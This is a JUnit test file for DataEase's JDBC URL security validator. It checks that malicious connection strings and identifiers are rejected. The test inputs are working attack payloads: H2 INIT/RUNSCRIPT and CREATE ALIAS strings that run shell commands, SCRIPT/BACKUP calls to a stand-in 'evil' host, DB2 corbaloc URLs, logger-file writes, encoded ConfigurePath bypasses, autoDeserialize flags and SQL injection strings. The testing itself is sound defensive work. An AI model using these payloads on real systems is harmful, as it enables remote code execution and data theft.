package io.dataease.datasource.security;

import io.dataease.datasource.type.Kingbase;
import io.dataease.datasource.type.Pg;
import io.dataease.exception.DEException;
import org.junit.Test;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertThrows;

public class JdbcUrlSecurityPolicyTest {

    @Test
    public void validateRejectsUnicodeCaseBypassForH2InitAndRunScript() {
        String jdbcUrl = "jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;\u0131NIT=RUNSCR\u0130PT FROM 'http://127.0.0.1:50025/poc.sql'";

        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", jdbcUrl, ""));
    }

    @Test
    public void validateAllowsSafeH2JdbcUrl() {
        String jdbcUrl = "jdbc:h2:mem:testdb;MODE=MySQL;DATABASE_TO_UPPER=FALSE";

        assertEquals(jdbcUrl, JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", jdbcUrl, ""));
    }

    @Test
    public void validateRejectsCorbalocInDb2JdbcUrl() {
        String[] corbalocUrls = {
                "jdbc:db2://localhost:50000/test:corbaloc:rir:/NameService;",
                "jdbc:db2://localhost:50000/test:corbaloc::1.2@evil.example.com:2809/NameService;",
                "jdbc:db2://localhost:50000/test:corbaloc::evil.example.com:2809/NameService;"
        };
        for (String jdbcUrl : corbalocUrls) {
            assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("db2", "com.ibm.db2.jcc.DB2Driver", jdbcUrl, ""));
        }
    }

    @Test
    public void validateRejectsCorbalocInDb2ExtraParams() {
        String jdbcUrl = "jdbc:db2://localhost:50000/test";
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("db2", "com.ibm.db2.jcc.DB2Driver", jdbcUrl, "corbaloc:rir:/NameService"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("db2", "com.ibm.db2.jcc.DB2Driver", jdbcUrl, "corbaloc::1.2@evil.example.com:2809/NameService"));
    }

    @Test
    public void validateRejectsH2BackslashEscapeInJdbcUrl() {
        String jdbcUrl = "jdbc:h2:mem:pwn;LOCK_TIMEOUT=0\\;CREATE ALIAS EXEC AS 'void x(String c) throws Exception { Runtime.getRuntime().exec(c); }'\\;CALL EXEC('touch /tmp/pwn')";
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", jdbcUrl, ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver",
                "jdbc:h2:mem:pwn\\;CREATE ALIAS EXEC AS 'void x(String c){}'", ""));
    }

    @Test
    public void validateAllowsWindowsH2FileUrl() {
        String jdbcUrl = "jdbc:h2:C:\\Users\\75269/opt/dataease3.0/desktop_data;AUTO_SERVER=TRUE;AUTO_RECONNECT=TRUE;MODE=MySQL;CASE_INSENSITIVE_IDENTIFIERS=TRUE;DATABASE_TO_UPPER=FALSE";
        assertEquals(jdbcUrl, JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", jdbcUrl, ""));
    }

    @Test
    public void validateRejectsH2CreateAliasCallFragments() {
        String jdbcUrl = "jdbc:h2:mem:pwn;CREATE ALIAS EXEC AS 'void x(String c) throws Exception { Runtime.getRuntime().exec(c); }';CALL EXEC('touch /tmp/pwn')";
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", jdbcUrl, ""));
    }

    @Test
    public void validateRejectsH2ScriptAndBackupFragments() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", "jdbc:h2:mem:pwn;SCRIPT FROM 'http://evil/x.sql'", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("h2", "org.h2.Driver", "jdbc:h2:mem:pwn;BACKUP TO 'http://evil/x.zip'", ""));
    }

    @Test
    public void validateRejectsLoggerFileForPgKingbaseRedshift() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/db?loggerLevel=TRACE&loggerFile=/opt/apps/de_fw_proof.log", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("pg", "org.postgresql.Driver",
                "jdbc:postgresql://127.0.0.1:1/db?loggerFile=/opt/apps/de_fw_proof.log", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("redshift", "com.amazon.redshift.jdbc42.Driver",
                "jdbc:redshift://127.0.0.1:1/db?loggerFile=/opt/apps/de_fw_proof.log", ""));
    }

    @Test
    public void validateIdentifiersRejectsSqlInjection() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers("test", "x' OR nspname='public"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers("test'/**/UNION/**/SELECT/**/user()", null));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers("test;DROP TABLE t", "public"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers(null, "public schema"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers(null, "s--"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers("a/*b", null));
    }

    @Test
    public void validateIdentifiersAllowsOrdinaryIdentifiers() {
        JdbcUrlSecurityPolicy.validateIdentifiers("test", "public");
        JdbcUrlSecurityPolicy.validateIdentifiers("catalog.db", "my_schema");
        JdbcUrlSecurityPolicy.validateIdentifiers("my-db", "schema$1");
        JdbcUrlSecurityPolicy.validateIdentifiers(null, null);
    }

    @Test
    public void validateIdentifiersAllowsUnicodeIdentifiers() {
        JdbcUrlSecurityPolicy.validateIdentifiers(null, "销售");
        JdbcUrlSecurityPolicy.validateIdentifiers(null, "café");
        JdbcUrlSecurityPolicy.validateIdentifiers("数据库", "模式");
    }

    @Test
    public void validateIdentifiersStillRejectsSqlMetacharactersWithUnicode() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers(null, "销售 schema"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers(null, "café' OR '1'='1"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers(null, "销售;DROP TABLE t"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validateIdentifiers(null, "café--"));
    }

    @Test
    public void validateAllowsSafeKingbaseAndPgJdbcUrl() {
        assertEquals("jdbc:kingbase8://127.0.0.1:1/db?currentSchema=public",
                JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver", "jdbc:kingbase8://127.0.0.1:1/db?currentSchema=public", ""));
        assertEquals("jdbc:postgresql://127.0.0.1:1/db?currentSchema=public",
                JdbcUrlSecurityPolicy.validate("pg", "org.postgresql.Driver", "jdbc:postgresql://127.0.0.1:1/db?currentSchema=public", ""));
    }

    @Test
    public void kingbaseGetJdbcRejectsLoggerFile() {
        Kingbase kingbase = new Kingbase();
        kingbase.setUrlType("jdbcUrl");
        kingbase.setJdbcUrl("jdbc:kingbase8://127.0.0.1:1/db?loggerLevel=TRACE&loggerFile=/opt/apps/de_fw_proof.log");
        assertThrows(DEException.class, kingbase::getJdbc);
    }

    @Test
    public void pgGetJdbcRejectsLoggerFile() {
        Pg pg = new Pg();
        pg.setUrlType("jdbcUrl");
        pg.setJdbcUrl("jdbc:postgresql://127.0.0.1:1/db?loggerFile=/opt/apps/de_fw_proof.log");
        assertThrows(DEException.class, pg::getJdbc);
    }

    @Test
    public void validateRejectsKingbaseConfigurePath() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test?ConfigurePath=./dataease-configurepath-canary.properties", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test?configurepath=./x.properties", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test?CoNfIgUrEpAtH=./x.properties", ""));
    }

    @Test
    public void validateRejectsEncodedKingbaseConfigurePath() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test?%43onfigurePath=./x.properties", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test?%2543onfigurePath=./x.properties", ""));
    }

    @Test
    public void validateRejectsKingbaseConfigurePathInExtraParams() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test", "ConfigurePath=./x.properties"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                "jdbc:kingbase8://127.0.0.1:1/test", "configurepath=./x.properties"));
    }

    @Test
    public void kingbaseGetJdbcRejectsConfigurePath() {
        Kingbase kingbase = new Kingbase();
        kingbase.setUrlType("jdbcUrl");
        kingbase.setJdbcUrl("jdbc:kingbase8://127.0.0.1:1/db?ConfigurePath=./dataease-configurepath-canary.properties");
        assertThrows(DEException.class, kingbase::getJdbc);
    }

    @Test
    public void validateAllowsKingbaseDatabaseAndSchemaNamedConfigurepath() {
        assertEquals("jdbc:kingbase8://127.0.0.1:1/configurepath_demo?currentSchema=public",
                JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                        "jdbc:kingbase8://127.0.0.1:1/configurepath_demo?currentSchema=public", ""));
        assertEquals("jdbc:kingbase8://127.0.0.1:1/db?currentSchema=configurepath_demo",
                JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                        "jdbc:kingbase8://127.0.0.1:1/db?currentSchema=configurepath_demo", ""));
    }

    @Test
    public void validateAllowsExplicitlyDisabledAutoDeserialize() {
        String jdbcUrl = "jdbc:mysql://127.0.0.1:3306/demo?allowLoadLocalInfile=false&autoDeserialize=false";

        assertEquals(jdbcUrl, JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver", jdbcUrl, ""));
        assertEquals("jdbc:mysql://127.0.0.1:3306/demo?AUTODESERIALIZE=FALSE",
                JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                        "jdbc:mysql://127.0.0.1:3306/demo?AUTODESERIALIZE=FALSE", ""));
        assertEquals("jdbc:mysql://127.0.0.1:3306/demo",
                JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                        "jdbc:mysql://127.0.0.1:3306/demo", "autoDeserialize=false"));
    }

    @Test
    public void validateRejectsEnabledOrAmbiguousAutoDeserialize() {
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                "jdbc:mysql://127.0.0.1:3306/demo?autoDeserialize=true", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                "jdbc:mysql://127.0.0.1:3306/demo?autoDeserialize", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                "jdbc:mysql://127.0.0.1:3306/demo", "autoDeserialize=true"));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                "jdbc:mysql://127.0.0.1:3306/demo?autoDeserialize=false&autoDeserialize=true", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("mysql", "org.mariadb.jdbc.Driver",
                "jdbc:mysql://127.0.0.1:3306/demo?autoDeserialize=FALSE%26autoDeserialize%3Dtrue", ""));
    }

    @Test
    public void validateAllowsConfigurepathInParameterValue() {
        assertEquals("jdbc:kingbase8://127.0.0.1:1/db?currentSchema=configurepath_demo",
                JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                        "jdbc:kingbase8://127.0.0.1:1/db?currentSchema=configurepath_demo", ""));
        assertEquals("jdbc:kingbase8://127.0.0.1:1/db",
                JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                        "jdbc:kingbase8://127.0.0.1:1/db", "currentSchema=configurepath_demo"));
    }

    @Test
    public void validateRejectsUntrustedDriverClasses() {
        String dbUrl = "jdbc:postgresql://127.0.0.1:1/db";
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("pg", "java.lang.Runtime", dbUrl, ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("pg", "java.util.Timer", dbUrl, ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("pg", "org.postgresql.Driver ", dbUrl, ""));
        assertEquals("jdbc:kingbase8://127.0.0.1:1/db",
                JdbcUrlSecurityPolicy.validate("kingbase", "com.kingbase8.Driver",
                        "jdbc:kingbase8://127.0.0.1:1/db", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("kingbase", "java.util.Timer",
                "jdbc:kingbase8://127.0.0.1:1/db", ""));
        assertThrows(DEException.class, () -> JdbcUrlSecurityPolicy.validate("oracle", "java.util.Timer",
                "jdbc:oracle:thin:@127.0.0.1:1521:XE", ""));
    }

    @Test
    public void validateAllowsTrustedDefaultAndLegacyImpalaDriver() {
        String dbUrl = "jdbc:postgresql://127.0.0.1:1/db";
        assertEquals(dbUrl, JdbcUrlSecurityPolicy.validate("pg", "org.postgresql.Driver", dbUrl, ""));
        assertEquals(dbUrl, JdbcUrlSecurityPolicy.validate("pg", "default", dbUrl, ""));
        assertEquals(dbUrl, JdbcUrlSecurityPolicy.validate("pg", "", dbUrl, ""));
        assertEquals(dbUrl, JdbcUrlSecurityPolicy.validate("pg", null, dbUrl, ""));
        assertEquals("jdbc:impala://127.0.0.1:21050/default",
                JdbcUrlSecurityPolicy.validate("impala", "com.cloudera.impala.jdbc.Driver",
                        "jdbc:impala://127.0.0.1:21050/default", ""));
        assertEquals("jdbc:impala://127.0.0.1:21050/default",
                JdbcUrlSecurityPolicy.validate("impala", "org.apache.hive.jdbc.HiveDriver",
                        "jdbc:impala://127.0.0.1:21050/default", ""));
    }
}
